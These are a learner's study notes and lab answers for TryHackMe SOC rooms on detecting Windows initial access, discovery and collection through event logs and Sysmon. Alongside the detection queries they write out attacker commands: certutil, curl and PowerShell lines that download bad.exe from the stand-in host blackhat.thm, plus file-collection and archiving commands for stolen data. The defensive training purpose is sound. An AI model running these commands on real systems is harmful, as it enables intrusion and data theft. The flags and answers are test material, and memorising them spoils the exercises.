# SOC/L1 - 9. Windows Threat Detection 1-2-3

# **Windows Threat Detection 1**

### Task 1 - Introduction

This room guides you through common Initial Access and Discovery techniques and teaches how to detect each one using just Windows event logs, the most common log source for real world SOC teams.

### Task 2 - Intro to Initial Access

**Initial Access:** Initial Access is the moment a threat actor successfully breaches a system's entry point, typically accomplished through either exposed services or human interaction. 

**Exposed Services:** Exposed network services create significant security risks by leaving systems vulnerable to automated scanning, weak password exploitation, and public-facing application attacks. 

![image.png](SOC%20L1%20-%209%20Windows%20Threat%20Detection%201-2-3/image.png)

- [T1133 / External Remote Services(opens in new tab)](https://attack.mitre.org/techniques/T1133/): Threat actors will look for exposed RDP/VNC/SSH with weak passwords to get remote access to the machine
- [T1190 / Exploit Public-Facing Application(opens in new tab)](https://attack.mitre.org/techniques/T1190/): Threat actors will look for misconfigured or vulnerable websites and applications

**User-Driven Methods:** User-driven initial access techniques exploit human interaction—such as phishing, malicious attachments, or unsafe software—to compromise internal systems that are not directly exposed to the internet.

- [T1566 / Phishing(opens in new tab)](https://attack.mitre.org/techniques/T1566/): Threat actors employ different phishing techniques, tricking users into launching the malware themselves
- [T1091 / Removable Media(opens in new tab)](https://attack.mitre.org/techniques/T1091/): Threat actors infect a USB device and hope that users will use the USB on multiple PCs

**Usage by Threat Actors:** Some Initial Access methods are getting popular, and others are declining, and there are many great threat reports on modern Initial Access tendencies (e.g. [Mandiant M-Trends 2025(opens in new tab)](https://services.google.com/fh/files/misc/m-trends-2025-en.pdf)). Nevertheless, as a SOC analyst, you should know that threat actors will use every chance to breach the target. For example, major ransomware groups like [Medusa(opens in new tab)](https://www.cisa.gov/news-events/cybersecurity-advisories/aa25-071a) or [Akira (opens in new tab)](https://www.cisa.gov/news-events/cybersecurity-advisories/aa24-109a)used all described techniques at least once in their campaigns.

**Answer the questions below**

> Which MITRE technique ID describes Initial Access via a vulnerable mail server?
> 

T1190

> Which Initial Access method relies on a user opening a malicious email attachment?
> 

Phishing 

### Task 3 - Initial Access via RDP

**Risks of Exposed RDP:** As a SOC analyst, you should know that if you expose RDP to the world and set a "12345678" password, your host will be breached within a few days. However, not everyone understands the security risks of an exposed RDP. According to [Censys Search(opens in new tab)](https://search.censys.io/search?resource=hosts&sort=RELEVANCE&per_page=25&virtual_hosts=EXCLUDE&q=services.service_name%3A+RDP), there are over 5,000,000 RDP-enabled machines right now, and many of them are already under threat actors' control. The problem is so widespread that defenders often call RDP the **R**ansomware **D**eployment **P**rotocol, emphasizing how often an RDP breach directly results in a ransomware attack.

**Detecting RDP Breach**

| **#** | **Step of Attack** | **Detection Opportunity** |
| --- | --- | --- |
| 1 | **Network Scan**
Botnet scans our IP and detects an exposed RDP port | N/A. Network attacks are out of the room scope |
| 2 | **RDP Brute Force**
Botnet starts a brute force of common user names
(Administrator, admin, support, etc.) | 1. Open Security logs and filter for the failed logins (event ID **4625**)
2. Filter for logon types **3** and **10**, meaning remote logons
3. Filter for logins from external IPs (use "Source IP" field)
4. That's it. You have detected a potential RDP brute force |
| 3 | **Initial Access via RDP**
After around 100 attempts, the botnet guesses
the correct password and enters the system | 1. Continue with the list from the previous step
2. Switch the event ID filter to **4624** (successful logins)
3. Check the account under which the logon was made
4. Now you know which account was used for the Initial Access |
| 4 | **Further Malicious Actions**
Two hours after the breach, the threat actor
logs in via RDP and reviews the Desktop | 1. Continue with the list from the previous step
2. Filter for logon type **10**, indicating interactive RDP login
3. Copy the "Logon ID" field from the logon event
4. Open Sysmon logs and search events with the same "Logon ID"
5. You will see all processes started by the threat actor via RDP |

**Logging Brute Force:** Interestingly, it is not that hard to spot an exposed RDP just from the Security logs. If you would assign a public IP to your server, disable the firewall, enable RDP, and wait around an hour - you would see the logs just like on the screenshot. Botnets around the world will immediately start brute forcing your server, generating hundreds of 4625 events that you won't miss! Note, however, that RDP can be breached without a brute force if threat actors [knew the credentials in advance(opens in new tab)](https://socradar.io/rdp-access-sales-on-dark-web-forums-detected-by-socradar/), but that is a topic for another room.

![Multiple failed logins per second indicating a brute force attack](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1748279616621.png)

**We can also open logs in powershell by writting code below:**

```bash
PS C:\Users\Administrator> cd Desktop
PS C:\Users\Administrator\Desktop> ls
PS C:\Users\Administrator\Desktop\Practice> cd RDP Case  
PS C:\Users\Administrator\Desktop\Practice> cd  '.\RDP Case\'  

```

**Define the XPath query to find the specific events**

```bash
$xPathQuery = "*[System/EventID=4625 and EventData[Data[@Name='LogonType']='3' or Data[@Name='LogonType']='10']]"
```

**Run the command using the XPath filter**

```bash
Get-WinEvent -Path 'RDP-Security.evtx' -FilterXPath $xPathQuery | ForEach-Object {
$eventXML = [xml]$*.ToXml()
[PSCustomObject]@{
TimeCreated    = $*.TimeCreated
TargetUserName = ($eventXML.Event.EventData.Data | Where-Object { $*.Name -eq 'TargetUserName' }).'#text'
IpAddress      = ($eventXML.Event.EventData.Data | Where-Object { $*.Name -eq 'IpAddress' }).'#text'
LogonType      = ($eventXML.Event.EventData.Data | Where-Object { $_.Name -eq 'LogonType' }).'#text'
}
}
```

This script analyzes a Windows event log file (`RDP-Security.evtx`) to detect **failed remote login attempts** (such as potential RDP brute-force attacks).

- **XPath Query (`$xPathQuery`)**:
    - **`EventID=4625`**: Targets **An account failed to log on** events.
    - **`LogonType='3'`**: Filters for **Network** logons (e.g., mapped network drives or network auth).
    - **`LogonType='10'`**: Filters for **Remote Interactive** logons (e.g., Remote Desktop / RDP).
- **`Get-WinEvent`**:
    - Filters the `.evtx` log at the engine level using `FilterXPath` for maximum speed.
- **XML Parsing & Extraction**:
    - Converts raw log entries into XML (`$_.ToXml()`).
    - Extracts crucial forensic data points into a clean table format:
        - **`TimeCreated`**: Timestamp of the failed attempt.
        - **`TargetUserName`**: The username targeted by the attacker/user.
        - **`IpAddress`**: The source IP address from where the login attempt originated.
        - **`LogonType`**: Whether it was a Network (3) or RDP (10) connection attempt.

![image.png](SOC%20L1%20-%209%20Windows%20Threat%20Detection%201-2-3/image%201.png)

An isolated Event 4625 usually points to a user typo or misconfigured network credential. However, seeing a **Type 3 Network failure for the default `ADMINISTRATOR` account** frequently indicates automated scanning, brute-force attempts, or password spraying coming over the network.

**Define the XPath query to find the specific events**

```bash
$xPathQuery = "*[System/EventID=4624 and EventData[Data[@Name='LogonType']='3' or Data[@Name='LogonType']='10']]"
```

**Run the command using the XPath filter**

```bash
Get-WinEvent -Path 'RDP-Security.evtx' -FilterXPath $xPathQuery | ForEach-Object {
$eventXML = [xml]$*.ToXml()
[PSCustomObject]@{
TimeCreated    = $*.TimeCreated
TargetUserName = ($eventXML.Event.EventData.Data | Where-Object { $*.Name -eq 'TargetUserName' }).'#text'
IpAddress      = ($eventXML.Event.EventData.Data | Where-Object { $*.Name -eq 'IpAddress' }).'#text'
LogonType      = ($eventXML.Event.EventData.Data | Where-Object { $*.Name -eq 'LogonType' }).'#text'
WorkStation    = ($eventXML.Event.EventData.Data | Where-Object { $*.Name -eq 'WorkstationName' }).'#text'
}
}
```

**`WorkStation` Field Added**: This version includes an extra property to extract the `WorkstationName` attribute from the XML event data. This allows you to identify the computer name or client hostname from which the logon attempt originated alongside its IP address.

For this task, open the VM and analyze the logs of the RDP breach scenario:**C:\Users\Administrator\Desktop\Practice\RDP Case\RDP-Security.evtx**

**Answer the questions below**

> Which user seems to be most actively brute-forced by botnets?
> 

Administrator 

> Which IP managed to breach the host via RDP (Logon Type 10)?
> 

203.205.34.107 

> Can you get the real Workstation Name (hostname) of the threat actor?
> 

DESKTOP-QNBC4UU

### Task 4 - Initial Access via Phishing

**Current State of Phishing:** Phishing remains a severe and persistent threat because internet-enabled users regularly bypass network firewalls by interacting with malicious content—an issue amplified by a 41-fold increase in attacks since ChatGPT's release—with malicious binaries and LNK attachments serving as key vectors for Windows breaches. 

**Binary Attachments:** Threat actors exploit user unfamiliarity with non-standard executable extensions (like `.com`, `.scr`, or `.cpl`) and default Windows file extension hiding to disguise malicious binaries (e.g., `invoice.pdf.exe`) as harmless documents or links. 

**LNK Attachments:** Threat actors bypass antivirus detection by hiding malicious scripts (like PowerShell or Visual Basic) inside LNK shortcut files, tricking users into executing harmful commands while expecting a legitimate file or website link.

**LNK With PowerShell Payload (Visit Our Website!.lnk)**

![File Explorer showing a "Visit Our Website!" LNK file that points to a malicious PowerShell code](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1747673587457.png)

Threat actors can include any command inside the LNK "Target" field, as well as set any shortcut icon. You can verify it by right-clicking the LNK file, selecting "Properties", and viewing the "Shortcut" tab. The case shown above, for example, downloads and executes a simplified version of RemcosRAT - malware used in many attacks on major companies and government agencies. The terminal below shows a full LNK payload. Threat actors frequently weaponize LNK files to evade detection:

- **Script Obfuscation:** Attackers create a shortcut that looks like a harmless document (e.g., using a PDF or Word icon) but set its internal target path to launch a hidden PowerShell command, downloading malware from a Command & Control (C2) server.
- **Antivirus Evasion:** Security tools often treat LNK files as simple configuration metadata rather than active code, making them less likely to trigger antivirus alerts compared to raw `.exe` binaries.
- **User Deception:** Because Windows hides the `.lnk` extension, a file named `Invoice.pdf.lnk` appears to the victim simply as `Invoice.pdf`.

An **LNK file** (with the `.lnk` file extension) is a **Windows Shortcut file**. Its name comes from the word "Link," and its primary purpose is to serve as a pointer to another file, folder, application, or network location on a computer. Instead of moving a large program file to your Desktop, Windows creates a small LNK file that points to the actual target binary located elsewhere (e.g., in `C:\Program Files\`).

In this task, you will investigate three phishing attachment examples stored in: **C:\Users\Administrator\Desktop\Practice\Phishing Case 1-3**

**Answer the questions below**

> Let's play the role of the untrained user and mindlessly open the COM file.
Run the [www.skype.com](http://www.skype.com/) file from the Phishing Case 1 folder, which flag do you get?
> 

THM{misleading_extension}

> Continue with the second attachment from the Phishing Case 2 folder.
From which URL does the malicious LNK download the next stage malware?
> 

[http://wp16.hqywlqpa.thm:8000/cgi-bin/f](http://wp16.hqywlqpa.thm:8000/cgi-bin/f) (Right-click on it, then select **Properties**.)

> Finally, move on to the Phishing Case 3 folder and review its content.
What is the name of the double-extension file you see there?
> 

best-cat.jpg.exe

### **Task 5 - Continuing Phishing Topic**

**LNK:** An **LNK file** is a Windows shortcut file that acts as a pointer to execute a target file, folder, or application—a feature threat actors frequently abuse to secretly launch malicious scripts while impersonating harmless documents.

**Detecting Malicious Download:** Sysmon simplifies hunting for malicious downloads by logging every stage of the attack—from initial browser or archive file access to final payload execution.

![Process tree of four events in a sequence: MS Edge is launched, Invoice.zip is downloaded, Invoice.pdf.exe is unpacked, and Invoice.pdf.exe is launched](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1747747387487.svg)

**Notes on LNK Attachments:** Unlike with binary attachments, LNK files have a very interesting and important capability - they leave little execution trace. Consider the case on the screenshot below, where a user downloaded LNK file that looks like a Google Chrome shortcut, but in fact runs some PowerShell payload. After the user launches the shortcut - Windows Explorer reads the "Target" field of the LNK and makes it look like explorer.exe launches PowerShell directly. Still, you can identify if it was indeed LNK phishing or another attack vector by looking for the preceding file creation events - LNK files must have appeared somewhere in Downloads before:

![Event Viewer screenshot showing that LNK execution is not logged, and malicious PowerShell commands will have the "explorer.exe" parent](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1747747387501.png)

This log is a **Sysmon Event ID 1 (Process Creation)** event, which records the exact command execution details when a new process is spawned. Field-by-Field Analysis

- **Image:** `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` — The executable process launched (`powershell.exe`).
- **CommandLine:** `"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -c sleep 10` — The exact command executed. The `c` flag passes a inline script command, forcing PowerShell to pause execution for 10 seconds (`sleep 10`).
- **CurrentDirectory:** `C:\` — The working directory where the command was initiated.
- **User:** `THM-PC\Administrator` — The account under which PowerShell ran.
- **IntegrityLevel:** `High` — Indicates the command was executed with administrative/elevated privileges.
- **ParentImage:** `C:\Windows\explorer.exe` — The parent process that spawned PowerShell (Windows File Explorer).

**Forensic Significance & Initial Access Indicator**

The highlighted combination of **`ParentImage: C:\Windows\explorer.exe`** and **`CommandLine: powershell.exe -c ...`** is a classic forensic indicator of a **weaponized shortcut (LNK) or file interaction**:

1. **User Interaction:** When a victim double-clicks an LNK file in File Explorer (`explorer.exe`), Explorer acts as the parent process to launch whatever target path the LNK file points to.
2. **Hidden Payload Execution:** Rather than launching a document, the LNK secretly instructed `explorer.exe` to spin up PowerShell directly to execute a command (`sleep 10`).
3. **Evasion Tactics:** Attackers commonly use short delays (`sleep`) to bypass automated sandbox detection before fetching their secondary C2 payload or executing malicious code.

In this task, let's try to investigate the third phishing case by checking the attached Sysmon logs:

![image.png](SOC%20L1%20-%209%20Windows%20Threat%20Detection%201-2-3/image%202.png)

This log is a **Sysmon Event ID 1 (Process Creation)** event capturing the direct execution of a disguised executable payload.  

- **UtcTime:** `2025-05-20 18:59:06.910` — The exact timestamp when the process was launched.
- **Image:** `C:\Users\Administrator\Pictures\best-cat.jpg.exe` — The full file path of the executable process that ran.
- **CommandLine:** `"C:\Users\Administrator\Pictures\best-cat.jpg.exe"` — The command line used to launch the target file.
- **User / ParentUser:** `THM-PC\Administrator` — The execution context was elevated under the Administrator account.
- **Hashes:** Captures standard file hashes (`MD5`, `SHA256`, `IMPHASH`), allowing analysts to immediately submit the binary signature to Threat Intel platforms like VirusTotal for identification.
- **ParentImage:** `C:\Windows\explorer.exe` — Indicates that the binary was launched directly via interactive user activity inside File Explorer (e.g., double-clicking the file).

Forensic Significance & Attack Vector: This event is a textbook example of a **double-extension initial access attack via malicious binary**:

1. **Double Extension Masquerading:** The file is named `best-cat.jpg.exe`. Because Windows hides known file extensions by default, this file would appear to the user simply as `best-cat.jpg` with an image icon.
2. **User Tricking:** The user believed they were opening an image file in their `Pictures` folder, but double-clicking it executed a compiled binary (`.exe`).
3. **Elevated Execution:** Because it ran under the `Administrator` account with `IntegrityLevel: High`, any actions performed by this binary (such as establishing a C2 connection or altering system files) will have full administrative rights on the system.

**C:\Users\Administrator\Desktop\Practice\Phishing Case 3\Phishing-Sysmon.evtx**

**Answer the questions below**

> Which file did the user download via the web browser?
> 

C:\Users\Administrator\Downloads\top-cats.zip (check event ID 1)

> In which folder did the user unarchive the suspicious file?
> 

C:\Users\Administrator\Pictures  (Check event ID 11)

> What is the process ID of the launched phishing malware?
> 

5484 (check event ID 1)

> Finally, which malicious domain did the malware try to connect to?
> 

[rjj.store](http://rjj.store) (check event ID 22)

### Task 6 - Initial Access via USB

**Risks of Removable Media:** Despite the shift to cloud services, threat actors still actively use infected USB drives (like Camaro Dragon or Raspberry Robin) because they bypass firewalls, operate offline, and spread automatically.

**USB Delivery Case:** Physical USB baiting attacks trick users into inserting malicious flash drives under the guise of legitimate corporate gifts, silently infecting systems upon connection.  

**Print Service Case:** Third-party print services can act as hidden infection vectors, silently spreading worms to clean USB drives that subsequently compromise home or enterprise networks. 

**Detecting an Infected USB:** Although there are many advanced techniques on how to run the malware from USB automatically as soon as the flash drive is plugged in, the majority of cases occur just because the user launches malware themselves. For example:

- Malware hides all legitimate files on USB and creates a malicious "**RECOVERY.lnk**" file
- Malware creates a "**Photos.exe**" binary and sets its icon to look like a simple folder
- Malware creates double-extension copies of all files, like "**photo_2024_1_12.jpg.exe**"

Interestingly, the detection of Initial Access via USB looks very similar to the phishing attachments. Since both methods rely on a user running malicious binary via a graphical interface (explorer.exe), you may have a hard time understanding how exactly the attack started. Still, in some cases, you may find evidence of execution from external drives like "E:\malware.exe":

![A process creation event where the process image starts from an E: disk letter (not the usual C:), indicating that the process originates from a USB](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1747750355473.svg)

For this task, you will investigate a typical attack chain via USB using the attached Sysmon logs:

**C:\Users\Administrator\Desktop\Practice\USB Case\USB-Sysmon.evtx**

**Answer the questions below**

> Which USB file was launched by the user?
> 

E:\Open Sandisk 4GB USB.exe (cherck event ID 1)

> Which suspicious file did the malware drop to the disk?
> 

C:\Users\Public\Documents\winupdate.exe (check event ID 11)

> To which other USB did the malware propagate?
> 

F:

### Task 7 - Conclusion

- The two most common Windows Initial Access methods are exposed services and user-driven attacks
- Initial Access via RDP can be easily detected using default authentication logs (4624/4625)
- User-driven attacks are best detected by process execution events, preferably Sysmon ones
- Each Initial Access method (like LNK) has unique features that you will learn through practice
    
    

# **Windows Threat Detection 2**

### Task 1 - Introduction

After breaching a host, threat actors are faced with a choice: quietly establish a backdoor to maintain long-term access or take immediate action to achieve their objectives. This room covers the second approach and continues your Windows threat detection journey by exploring what typically follows the Initial Access, beginning with Discovery and Collection.

### Task 2 - Discovery Overview

**Situational Awareness:** Following Initial Access, threat actors may immediately execute Discovery and Collection tactics to locate sensitive target data and map out the host before taking further action. 

![image.png](SOC%20L1%20-%209%20Windows%20Threat%20Detection%201-2-3/image%203.png)

**Discovery Commands:** Upon gaining access to an unfamiliar system, threat actors immediately perform discovery to determine their current user privileges and map out the victim's environment.

| **Discovery Purpose** | **Common CMD / PowerShell Commands** |
| --- | --- |
| **Files and Folders**
(To find out the host purpose, victim's job, or their interests) | `type <file>`, `Get-Content <file>`, `dir <folder>`, `Get-ChildItem <folder>` |
| **Users and Groups**
(To find out who uses the host and with which privileges) | `whoami`, `net user`, `net localgroup`, `query user`, `Get-LocalUser` |
| **System and Apps**
(To find out vulnerabilities or apps to steal data from) | `tasklist /v`, `systeminfo`, `wmic product get name,version`, `Get-Service` |
| **Network Settings**
(To find out if the host belongs to a corporate network) | `ipconfig /all`, `netstat -ano`, `netsh advfirewall show allprofiles` |
| **Active Antivirus**
(To find out how risky it is to continue the attack without being blocked) | `Get-WmiObject -Namespace "root\SecurityCenter2" -Query "SELECT * FROM AntivirusProduct"` |

**Discovery Process:** Automated malware initial access attachments run immediate discovery commands to profile the host and evade unwanted environments before establishing command-and-control for hands-on-keyboard attackers. 

**Answer the questions below**

> Open CMD and type "net user Administrator". Which privileged group does the user belong to?
> 

Administrators 

> Open Event Viewer and try to find your command in Sysmon logs. What is the "Image" field of the net command you just run?
> 

C:\Windows\System32\net.exe (check event ID 1 , parent image )

### Task 3 - Detecting Discovery

**Discovery via CMD:** Threat actors favor native command-line binaries like `whoami` for discovery because they are built into Windows, though spawning these utilities creates clear process execution logs for defenders. 

```sql
C:\Users\victim\Downloads\invoice.pdf.exe
├── C:\Windows\System32\cmd.exe
│   ├── ipconfig                                 // Show network settings
│   ├── whoami /priv                             // Show user permissions
│   ├── dir                                      // List current directory
│   ├── net user                                 // List all local users
│   ├── tasklist /v                              // Show running processes
│   └── wmic computersystem get model            // Query for laptop model
└── C:\Windows\...\powershell.exe
    ├── Get-Service	                             // List active services
    └── Get-MpPreference                         // Check MS Defender settings
```

**Discovery via GUI:** Interactive RDP access enables attackers to conduct system discovery through Windows GUI tools, avoiding standard command-line commands and forcing defenders to monitor management console process trees instead.  

```sql
C:\Windows\System32\explorer.exe
├── C:\Windows\System32\cmd.exe                                   // Attacker can still use CMD!
│   └── ...
├── C:\Windows\system32\mmc.exe C:\Windows\system32\compmgmt.msc  // Open Computer Management
├── C:\Windows\system32\control.exe netconnections                // List network adapters
├── C:\Windows\ImmersiveControlPanel\SystemSettings.exe [...]     // Access settings panel
├── C:\Windows\system32\notepad.exe C:\...\secrets.txt            // Read a text file
└── C:\Windows\system32\taskmgr.exe                               // Run Task Manager
```

**Detecting Discovery:** Detecting discovery relies on tracking clusters of command-line events via **Sysmon Event ID 1** and correlating `ProcessId` to `ParentProcessId` to separate legitimate IT execution from malicious process trees.

![The process tree of a typical phishing attachment: explorer.exe launches the malware, the malware spawns CMD, and CMD runs a discovery command.](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1748890671175.svg)

For this task, open the VM and run a phishing attachment sample located at: **C:\Users\Administrator\Desktop\Practice\Task 3\invoice.pdf.exe**

**Answer the questions below**

> Looking at Sysmon logs, what is the first command the invoice.pdf.exe executes?
> 

whoami

> Which command did the malware use to check the presence of MS Defender EDR?
> 

cmd /c "tasklist /v | findstr MsSense.exe || echo No MS Defender EDR"

> To which domain did the malware send the discovered data?
> 

[exfil.beecz.cafe](http://exfil.beecz.cafe) (check event ID 11)

 

### Task 4 - Collection Overview

**Searching Secrets:** After profiling the victim environment, threat actors extract value by stealing sensitive credentials and targeted host data to exfiltrate off the network.

![image.png](SOC%20L1%20-%209%20Windows%20Threat%20Detection%201-2-3/image%204.png)

**Collection Targets:** Threat actors tailor their collection targets to their specific goals by searching for sensitive flat files, Windows Registry keys, and process memory data to extract credentials or corporate intelligence. 

**Exfiltrating Data:** Threat actors exfiltrate stolen data by leveraging legitimate cloud services, public platforms, or domain-spoofed C2 servers to blend into normal network traffic and bypass detection.

A `parent process` is a computer process that creates and spawns another process (known as a child process) during its execution.

When a program runs and needs to execute a task using a separate utility or script, it makes a request to the operating system kernel to launch that new process. The original program becomes the parent, and the newly spawned program becomes the `child process`.

**Hierarchy & Inheritance:** Operating systems structure processes in a parent-child tree hierarchy. A child process often inherits attributes, security privileges, and environment variables from its parent.

**Process Identifiers:** The parent process is assigned a unique Process ID (PID). The child process is given its own PID, along with a reference to its creator called the Parent Process ID (PPID).

**Control:** A parent process can monitor, manage, or wait for the child process to finish executing before resuming its own tasks.

Parent Process: stealer.exe (PID: 4872)
Child Process: cmd.exe (PID: 5456)

Here, stealer.exe launched cmd.exe to execute the directory creation command (mkdir).

![image.png](SOC%20L1%20-%209%20Windows%20Threat%20Detection%201-2-3/image%205.png)

**Image Executed (`C:\Windows\System32\cmd.exe`):** This is the executable file that was launched to run the command. `cmd.exe` is the native Windows Command Prompt tool, which is commonly leveraged by system administrators and attackers alike to execute command-line instructions.

`cmd.exe` (Windows Command Processor) is the default command-line interpreter for the Windows operating system. It provides a text-based interface that allows users, scripts, and applications to interact directly with the operating system by typing specific commands rather than clicking through a graphical user interface (GUI).

**Living off the Land (LotL):** Attackers often use `cmd.exe` to run malicious commands without introducing custom malware binaries, making detection harder for simple antivirus programs.

**`THM-DFIR-VM-2\Administrator`:** This indicates the account identity and permissions under which the process was executed. Here, `THM-DFIR-VM-2` is the hostname of the computer, and `Administrator` shows that the process ran with elevated administrative privileges.

**`C:\Users\Administrator\Desktop\Practice\Task 5\`):** This is the active working folder location where the command was initiated from. Any relative file paths referenced by the command would be resolved relative to this folder location.

**Breakdown of the Command Line**

- **`cmd /c`**: Instructs the Windows Command Processor to execute the specified string as a command and then terminate immediately.
- **`mkdir`**: The command used to create a new folder/directory.
- **`%%temp%%\staging_58f1`**: Resolves to the user's temporary directory path (e.g., `C:\Users\Administrator\AppData\Local\Temp\staging_58f1`) and creates a folder named `staging_58f1`.

`%TEMP%` is a system environment variable in Windows that points to the folder location where the operating system and applications temporarily store data.

![image.png](SOC%20L1%20-%209%20Windows%20Threat%20Detection%201-2-3/image%206.png)

**ParentProcessId:** `4872` — the process ID assigned by the Windows kernel to the parent process while it was running.

**ParentImage:** `C:\Users\Administrator\Desktop\Practice\Task 5\stealer.exe` — the executable file responsible for launching the child process (`cmd.exe`).

**ParentCommandLine:** `"C:\Users\Administrator\Desktop\Practice\Task 5\stealer.exe"` — the command-line string used to execute the parent process itself.

**ParentUser:** `THM-DFIR-VM-2\Administrator` — the user account under which the parent process was executing.

![image.png](SOC%20L1%20-%209%20Windows%20Threat%20Detection%201-2-3/image%207.png)

Image Executed: This indicates that **Windows PowerShell** was launched to execute a script or command line instruction.

C:\Windows\System32\: The default system folder where core Windows operating system utilities reside.

WindowsPowerShell\v1.0\: The default directory path for PowerShell binaries (the v1.0 folder name is kept for backward compatibility across newer PowerShell versions).

powershell.exe: The main executable file for Microsoft's task automation and configuration management framework.

The **command line** is a text-based input field used to pass specific instructions to a computer's operating system. 

- **`powershell`**: Launches the Windows PowerShell executable.
- **`c` (or `Command`)**: Tells PowerShell to run the command string provided inside the quotes and then exit immediately.
- **`"Get-ClipBoard ... "`**: The script block containing the actions to perform:
    - **`Get-ClipBoard`**: A built-in PowerShell cmdlet that extracts whatever text or data is currently stored in the user's Windows clipboard buffer.
    - **`>`**: The standard redirection operator. It takes the output produced on the left side (`Get-ClipBoard`) and writes it directly to the file specified on the right side, overwriting any existing file with that name.
    - **`$env:Temp\staging_58f1\clipboard.txt`**: The target output path. `$env:Temp` dynamically expands to the user's temporary directory path (e.g., `C:\Users\Administrator\AppData\Local\Temp`), directing the clipboard contents to be saved as `clipboard.txt` inside the `staging_58f1` folder.

**Answer the questions below**

> What is the Facebook password that the user saved in Chrome? (Chrome menu > Passwords and autofill > Password Manager)
> 

nsAghv51BBav90!

> Which interesting SSH key does the user store on disk? (Start your search from C:\Users\Administrator\)
> 

thm-access-database.key

> What is the secret PDF file explaining TryHackMe's internal network? (Look for the file on the Desktop, Downloads, and Documents)
> 

thm-network-diagram-2025.pdf

### Task 5 - Detecting Collection

**Detecting Collection:** Threat actors hunt for and access specific target files via command-line or GUI tools to collect sensitive data.

| **Command Example** | **Description** |
| --- | --- |
| `notepad.exe C:\Users\<user>\Desktop\finances-2025.csv` | Threat actors used Notepad to check content of the interesting file |
| CMD: `type debug-logs.txt | findstr password > C:\Temp\passwords.txt` | Threat actors searched for the "password" keyword in a specific file |
| PowerShell: `Get-ChildItem C:\Users\<user> -Recurse -Filter *.pdf` | Threat actors searched for PDF files in the user's home folder |
| PowerShell: `copy C:\Users\<user>\AppData\Roaming\Signal С:\Temp\` | Threat actors copied Signal chat history to the Temp directory |
| PowerShell: `Compress-Archive С:\Temp\ С:\Temp\stolen_data.zip` | Threat actors archived the stolen data, preparing for exfiltration |
| `7za.exe a -tzip C:\Temp\stolen_data.zip С:\\Temp\\*.*` | Alternatively, threat actors can use the existing archiving software like 7-Zip |

**Collection Examples:** Threat actors manually open sensitive files using standard text editors and compress them with 7-Zip for exfiltration.

![A process table showing a creation of multiple Notepad and Wordpad processes accessing financial records and other sensitive documents.](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1749742989547.png)

*Manual collection of DOCX and TXT documents (thedfirreport.com)*

**Data Stealers:** Automated data stealers collect sensitive credentials natively through compiled malware code rather than visible shell commands.

![A C# function of the Gremlin stealer aimed to steal Telegram data without running any CMD commands.](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1749742989642.png)

*Data stealer function stealing Telegram sessions (unit42.paloaltonetworks.com)*

**C:\Users\Administrator\Desktop\Practice\Task 5\stealer.exe** Note: You can start answering the question as soon as the malware is launched.

**Answer the questions below**

> Looking at Sysmon logs, what directory does the stealer create?
> 

staging_58f1

> Which three file extensions does the malware search for? Format: Separate by comma in alphabetic order (e.g. bat, txt)
> 

docx, pdf, xlsx (run the file or command line in cmd)

> Which PowerShell cmdlet does the malware use to get clipboard content?
> 

Get-ClipBoard (comand line , event ID 1)

> Which domain does the malware exfiltrate the data to?
> 

[collecteddata-storage-2025.s3.amazonaws.com](http://collecteddata-storage-2025.s3.amazonaws.com/) (event ID 22)

 

![image.png](SOC%20L1%20-%209%20Windows%20Threat%20Detection%201-2-3/image%208.png)

**QueryName** is the exact domain name or hostname that a process requested the system to resolve into an IP address. ****It reveals the web domain the application is attempting to reach (e.g., `collecteddata-storage-2025.s3.amazonaws.com`).

**QueryName** serves as a critical **Indicator of Compromise (IOC)**, helping analysts identify malicious Command and Control (C2) servers, phishing domains, or cloud storage buckets used for data exfiltration.

**QueryName** ([collecteddata-storage-2025.s3.amazonaws.com](http://collecteddata-storage-2025.s3.amazonaws.com/)): The malware is reaching out to an attacker-controlled AWS S3 cloud storage bucket. This confirms the destination where the gathered staging data will be exfiltrated.

**QueryResults:** Returns the resolved IP addresses (e.g., `52.217.193.129`, `54.231.235.81`) pointing to Amazon Web Services infrastructure hosting the target bucket.

**Image (`...\\stealer.exe`):** Identifies `stealer.exe` as the responsible binary making the DNS request, proving that the stealer malware handles the exfiltration network communication directly.

### Task 6 - Ingress Tool Transfer

**Ingress Tool Transfer:** Threat actors use Ingress Tool Transfer to download additional scripts, tools, or ransomware to a compromised host to expand their access and complete their objectives. 

**Common Transfer Methods**

| **Ingress Tool Transfer Command** | **Common CMD / PowerShell Commands** |
| --- | --- |
| Via Certutil | `certutil.exe -urlcache -f https://blackhat.thm/bad.exe good.exe` |
| Via Curl (Windows 10+) | `curl.exe https://blackhat.thm/bad.exe -o good.exe` |
| Via PowerShell [IWR(opens in new tab)](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/invoke-webrequest) | `powershell -c "Invoke-WebRequest -Uri 'https://blackhat.thm/bad.exe' -OutFile 'good.exe'"` |
| Via Graphical Interface | No need to use CMD, just copy-paste malware via RDP or download them via a web browser! |

`certutil.exe -urlcache -f [https://blackhat.thm/bad.exe](https://blackhat.thm/bad.exe) good.exe`

This command demonstrates a common native living-off-the-land (LotL) technique where an attacker uses a built-in Windows utility to perform Ingress Tool Transfer. **Command Breakdown** `certutil.exe`: A legitimate, built-in Windows command-line utility designed for managing administrative certificates and certification authorities.`-urlcache`: A switch used to manage the local URL cache. When combined with a URL, it instructs certutil to fetch a file from the internet.`-f`: Forces certutil to fetch the file directly from the URL, bypassing any cached copy.[https://blackhat.thm/bad.exe](https://blackhat.thm/bad.exe): The remote source URL containing the malicious payload or secondary tool. `good.exe`: The local output filename. The attacker renames the downloaded payload (bad.exe $\rightarrow$ good.exe) to mask its identity and evade simple filename-based detections.

